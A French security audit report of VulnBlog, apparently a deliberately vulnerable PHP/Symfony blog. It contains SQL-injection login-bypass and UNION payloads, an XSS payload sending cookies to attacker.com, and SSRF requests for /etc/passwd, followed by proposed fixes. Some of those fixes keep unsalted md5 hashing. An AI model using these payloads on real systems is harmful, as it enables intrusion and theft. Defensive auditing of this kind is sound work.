# AUDIT DE SÉCURITÉ - APPLICATION VULNBLOG
## Rapport d'Audit Solo - Méthodologie et Correctifs

**Date**: 18 décembre 2025  
**Application**: VulnBlog  
**Type**: Audit de code et test d'intrusion  
**Outils utilisés**: BurpSuite Community, Analyse statique du code source

---

## TABLE DES MATIÈRES

1. [Méthodologie d'Audit](#1-méthodologie-daudit)
2. [Failles Identifiées](#2-failles-identifiées)
3. [Détails d'Exploitation](#3-détails-dexploitation)
4. [Correctifs Proposés](#4-correctifs-proposés)
5. [Conclusion](#5-conclusion)

---

## 1. MÉTHODOLOGIE D'AUDIT

### 1.1 Approche Générale

L'audit a été réalisé en suivant une méthodologie structurée combinant:
- **Analyse statique du code source** (code review)
- **Analyse dynamique** avec BurpSuite
- **Tests manuels** des fonctionnalités

### 1.2 Étapes de l'Audit

#### Phase 1: Analyse Statique du Code
1. **Examen de la structure du projet**
   - Identification des contrôleurs (`src/Controller/`)
   - Analyse des repositories (`src/Repository/`)
   - Vérification des configurations (`config/packages/`)

2. **Recherche de patterns vulnérables**
   - Requêtes SQL construites dynamiquement
   - Utilisation de fonctions non sécurisées (`shell_exec`, `file_get_contents`)
   - Absence de validation d'entrées
   - Gestion des sessions et authentification

#### Phase 2: Analyse Dynamique avec BurpSuite
1. **Configuration de BurpSuite**
   - Configuration du proxy (127.0.0.1:8080)
   - Installation du certificat CA dans le navigateur
   - Activation de l'interception des requêtes

2. **Cartographie de l'application**
   - Navigation manuelle pour découvrir toutes les routes
   - Utilisation du Spider de BurpSuite
   - Identification des endpoints sensibles

3. **Tests d'intrusion**
   - Interception et modification des requêtes
   - Injection de payloads malveillants
   - Analyse des réponses pour identifier les vulnérabilités

#### Phase 3: Tests Ciblés
Pour chaque faille identifiée en analyse statique:
- Reproduction avec BurpSuite
- Validation de l'exploitabilité
- Documentation avec captures d'écran

### 1.3 Outils Utilisés

- **BurpSuite Community Edition**: Proxy, intercepteur, repeater
- **Navigateur**: Firefox avec extension FoxyProxy
- **Éditeur de code**: Analyse du code source PHP/Symfony
- **Terminal**: Tests de connexion et vérifications

---

## 2. FAILLES IDENTIFIÉES

### 2.1 Liste des Failles Critiques

| # | Faille | Criticité | Localisation | CVE Potentiel |
|---|--------|-----------|--------------|---------------|
| 1 | SQL Injection (Login) | Critique | `UserRepository::getUserLogin()` | CWE-89 |
| 2 | SQL Injection (Recherche) | Critique | `PostRepository::search()` | CWE-89 |
| 3 | XSS (Stored) | Haute | Commentaires, About Me | CWE-79 |
| 4 | SSRF | Haute | `Avatar::getFromUrl()` | CWE-918 |
| 5 | Command Injection | Critique | `UserController::resizeAvatar()` | CWE-78 |

---

## 3. DÉTAILS D'EXPLOITATION

### 3.1 SQL Injection dans le Login

#### Localisation
**Fichier**: `src/Repository/UserRepository.php:71`

```php
public function getUserLogin(string $email, string $password): false|array
{
    $hashedPassword = md5($password);
    $rawSql = "SELECT * FROM user WHERE email = '$email' AND password = '$hashedPassword' LIMIT 1";
    $conn = $this->getEntityManager()->getConnection();
    $stmt = $conn->prepare($rawSql);
    return $stmt->executeQuery([])->fetchAssociative();
}
```

#### Problème
La variable `$email` est directement concaténée dans la requête SQL sans échappement, permettant l'injection de code SQL.

#### Méthode d'Exploitation avec BurpSuite

1. **Intercepter la requête de login**
   - Naviguer vers `/login`
   - Saisir n'importe quel email/password
   - Dans BurpSuite, intercepter la requête POST

2. **Modifier le paramètre email**
   ```
   POST /login HTTP/1.1
   Host: localhost:8000
   Content-Type: application/x-www-form-urlencoded
   
   email=admin@admin.com' OR '1'='1'--&password=anything
   ```

3. **Résultat attendu**
   - Bypass de l'authentification
   - Connexion en tant que premier utilisateur de la base (généralement l'admin)

#### Preuve à Capturer
- **Capture 1**: Requête interceptée dans BurpSuite avec le payload SQL
- **Capture 2**: Réponse du serveur (redirection vers `/`)
- **Capture 3**: Page d'accueil montrant l'utilisateur connecté

---

### 3.2 SQL Injection dans la Recherche

#### Localisation
**Fichier**: `src/Repository/PostRepository.php:61`

```php
public function search(string $query): array|false
{
    $rawSql = "SELECT * FROM post WHERE content LIKE '%" . $query . "%' OR title LIKE '%" . $query . "%' ORDER BY date DESC";
    $conn = $this->getEntityManager()->getConnection();
    $stmt = $conn->prepare($rawSql);
    return $stmt->executeQuery([])->fetchAllAssociative();
}
```

#### Problème
La variable `$query` est directement concaténée dans la requête SQL.

#### Méthode d'Exploitation avec BurpSuite

1. **Intercepter la recherche**
   - Effectuer une recherche sur le site
   - Intercepter `GET /search?s=test`

2. **Injecter une requête UNION**
   ```
   GET /search?s=test' UNION SELECT id,email,password,username,firstname,lastname,avatar,aboutMe,isAdmin,reset FROM user-- HTTP/1.1
   ```

3. **Résultat attendu**
   - Extraction des données utilisateurs (emails, mots de passe hashés)

#### Preuve à Capturer
- **Capture 1**: Requête GET modifiée dans BurpSuite
- **Capture 2**: Réponse HTML contenant les données utilisateurs
- **Capture 3**: Code source de la page montrant les données dans le DOM

---

### 3.3 XSS (Cross-Site Scripting)

#### Localisation
- `src/Controller/BlogController.php:47` (commentaires)
- `src/Controller/UserController.php:184` (about me)

#### Problème
Les entrées utilisateur ne sont pas échappées avant d'être affichées dans les templates Twig.

#### Méthode d'Exploitation avec BurpSuite

1. **Intercepter la requête de commentaire**
   ```
   POST /post/1/comment HTTP/1.1
   Content-Type: application/x-www-form-urlencoded
   
   comment=<script>alert('XSS')</script>
   ```

2. **Vol de cookies**
   ```
   comment=<script>document.location='http://attacker.com/steal?cookie='+document.cookie</script>
   ```

#### Preuve à Capturer
- **Capture 1**: Requête POST avec payload XSS
- **Capture 2**: Commentaire affiché avec script exécuté (alerte)
- **Capture 3**: Code source HTML montrant le script non échappé

---

### 3.4 SSRF (Server-Side Request Forgery)

#### Localisation
**Fichier**: `src/Services/Avatar.php:18`

```php
$content = file_get_contents($url);
```

#### Problème
Aucune validation de l'URL, permettant d'accéder à des ressources internes.

#### Méthode d'Exploitation avec BurpSuite

1. **Intercepter l'upload depuis URL**
   ```
   POST /user/avatar/url/2 HTTP/1.1
   Content-Type: application/x-www-form-urlencoded
   
   url=file:///etc/passwd
   ```

2. **Accéder à des services internes**
   ```
   url=http://127.0.0.1:3306
   url=http://localhost/admin
   ```

#### Preuve à Capturer
- **Capture 1**: Requête avec URL malveillante
- **Capture 2**: Contenu de `/etc/passwd` visible dans l'avatar
- **Capture 3**: Tentative d'accès à un service interne

---

### 3.5 Command Injection

#### Localisation
**Fichier**: `src/Controller/UserController.php:169`

```php
$command = 'convert ' . $avatarFile . ' -resize 200x200 ' . $avatarFile;
shell_exec($command);
```

#### Problème
La commande système est construite avec des données utilisateur sans validation.

#### Méthode d'Exploitation

1. **Modifier le nom de fichier avatar** (via IDOR)
2. **Injecter une commande** dans le nom
3. **Appeler resize**

#### Preuve à Capturer
- **Capture 1**: Nom de fichier avec injection
- **Capture 2**: Requête GET vers resize
- **Capture 3**: Résultat de la commande (fichier créé, etc.)

---

## 4. CORRECTIFS PROPOSÉS

### 4.1 SQL Injection

#### Correctif pour UserRepository

**Fichier**: `src/Repository/UserRepository.php`

**AVANT** (vulnérable):
```php
public function getUserLogin(string $email, string $password): false|array
{
    $hashedPassword = md5($password);
    $rawSql = "SELECT * FROM user WHERE email = '$email' AND password = '$hashedPassword' LIMIT 1";
    $conn = $this->getEntityManager()->getConnection();
    $stmt = $conn->prepare($rawSql);
    return $stmt->executeQuery([])->fetchAssociative();
}
```

**APRÈS** (sécurisé):
```php
public function getUserLogin(string $email, string $password): false|array
{
    $hashedPassword = md5($password);
    $rawSql = "SELECT * FROM user WHERE email = :email AND password = :password LIMIT 1";
    $conn = $this->getEntityManager()->getConnection();
    $stmt = $conn->prepare($rawSql);
    return $stmt->executeQuery([
        'email' => $email,
        'password' => $hashedPassword
    ])->fetchAssociative();
}
```

**Mieux encore**: Utiliser Doctrine QueryBuilder:
```php
public function getUserLogin(string $email, string $password): false|array
{
    $hashedPassword = md5($password);
    return $this->createQueryBuilder('u')
        ->where('u.email = :email')
        ->andWhere('u.password = :password')
        ->setParameter('email', $email)
        ->setParameter('password', $hashedPassword)
        ->setMaxResults(1)
        ->getQuery()
        ->getOneOrNullResult();
}
```

#### Correctif pour PostRepository

**Fichier**: `src/Repository/PostRepository.php`

**AVANT** (vulnérable):
```php
public function search(string $query): array|false
{
    $rawSql = "SELECT * FROM post WHERE content LIKE '%" . $query . "%' OR title LIKE '%" . $query . "%' ORDER BY date DESC";
    $conn = $this->getEntityManager()->getConnection();
    $stmt = $conn->prepare($rawSql);
    return $stmt->executeQuery([])->fetchAllAssociative();
}
```

**APRÈS** (sécurisé):
```php
public function search(string $query): array|false
{
    $escapedQuery = '%' . addslashes($query) . '%';
    return $this->createQueryBuilder('p')
        ->where('p.content LIKE :query')
        ->orWhere('p.title LIKE :query')
        ->setParameter('query', $escapedQuery)
        ->orderBy('p.date', 'DESC')
        ->getQuery()
        ->getResult();
}
```

---

### 4.2 XSS

#### Correctif

**Les templates Twig échappent automatiquement**, mais vérifier que tous les affichages utilisent des doubles accolades avec échappement et non avec le filtre raw.

**Pour les commentaires**:
Utiliser la syntaxe Twig avec échappement : `comment.content|escape` entre doubles accolades ouvrantes et fermantes.

**Pour aboutMe**:
Utiliser la syntaxe Twig avec échappement : `user.aboutMe|escape` entre doubles accolades ouvrantes et fermantes.

*Note: En code Twig, cela se traduit par deux accolades ouvrantes suivies de la variable avec le filtre escape, puis deux accolades fermantes (syntaxe standard Twig pour l'échappement).*

**Validation côté serveur**:
```php
use Symfony\Component\Validator\Constraints as Assert;

#[Assert\NotBlank]
#[Assert\Length(max: 5000)]
private ?string $content = null;
```

---

### 4.3 SSRF

#### Correctif

**Fichier**: `src/Services/Avatar.php`

**AVANT**:
```php
public function getFromUrl(string $url): string|false
{
    try {
        $content = file_get_contents($url);
    } catch (\Exception $e) {
        return false;
    }
    return $content;
}
```

**APRÈS**:
```php
public function getFromUrl(string $url): string|false
{
    // Valider le schéma
    $parsedUrl = parse_url($url);
    if (!in_array($parsedUrl['scheme'] ?? '', ['http', 'https'])) {
        return false;
    }
    
    // Bloquer les IPs privées et localhost
    $host = $parsedUrl['host'] ?? '';
    $ip = gethostbyname($host);
    
    if (filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE) === false) {
        return false;
    }
    
    // Utiliser cURL avec validation
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, false);
    curl_setopt($ch, CURLOPT_PROTOCOLS, CURLPROTO_HTTP | CURLPROTO_HTTPS);
    curl_setopt($ch, CURLOPT_REDIR_PROTOCOLS, CURLPROTO_HTTP | CURLPROTO_HTTPS);
    curl_setopt($ch, CURLOPT_TIMEOUT, 5);
    curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 5);
    
    $content = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    
    if ($httpCode !== 200 || $content === false) {
        return false;
    }
    
    // Vérifier que c'est une image
    $imageInfo = @getimagesizefromstring($content);
    if ($imageInfo === false) {
        return false;
    }
    
    return $content;
}
```

---

### 4.4 Command Injection

#### Correctif

**Fichier**: `src/Controller/UserController.php`

**AVANT**:
```php
$command = 'convert ' . $avatarFile . ' -resize 200x200 ' . $avatarFile;
shell_exec($command);
```

**APRÈS**:
```php
// Utiliser l'extension GD de PHP au lieu de ImageMagick
$image = imagecreatefromstring(file_get_contents($avatarFile));

if ($image === false) {
    $this->addFlash('error', 'Invalid image file');
    return $this->redirectToRoute('app_user');
}

$width = imagesx($image);
$height = imagesy($image);
$newWidth = 200;
$newHeight = 200;

$resized = imagecreatetruecolor($newWidth, $newHeight);
imagecopyresampled($resized, $image, 0, 0, 0, 0, $newWidth, $newHeight, $width, $height);

// Sauvegarder selon le type
$extension = strtolower(pathinfo($avatarFile, PATHINFO_EXTENSION));
switch ($extension) {
    case 'jpg':
    case 'jpeg':
        imagejpeg($resized, $avatarFile, 90);
        break;
    case 'png':
        imagepng($resized, $avatarFile);
        break;
    case 'gif':
        imagegif($resized, $avatarFile);
        break;
}

imagedestroy($image);
imagedestroy($resized);
```

---

## 5. CONCLUSION

### 5.1 Résumé des Failles

L'audit a révélé **5 failles de sécurité** dont:
- **3 critiques** (SQL Injection, Command Injection)
- **2 hautes** (XSS, SSRF)

### 5.2 Impact Global

Ces failles permettent:
- **Accès non autorisé** aux données utilisateurs
- **Élévation de privilèges** (devenir admin)
- **Exécution de code à distance** (RCE)
- **Compromission complète** du serveur

### 5.3 Priorité des Correctifs

1. **Urgent**: SQL Injection, Command Injection, SSRF
2. **Important**: XSS

### 5.4 Recommandations Générales

1. **Formation de l'équipe** aux bonnes pratiques de sécurité
2. **Revue de code systématique** avant chaque déploiement
3. **Tests de sécurité automatisés** (SAST/DAST)
4. **Mise en place d'un WAF** (Web Application Firewall)
5. **Audits de sécurité réguliers** (annuels minimum)

---

**Fin du Rapport d'Audit Solo**

*Ce document décrit la méthodologie de recherche de failles et les correctifs proposés. Les correctifs ne sont PAS appliqués dans ce rapport, conformément aux instructions.*

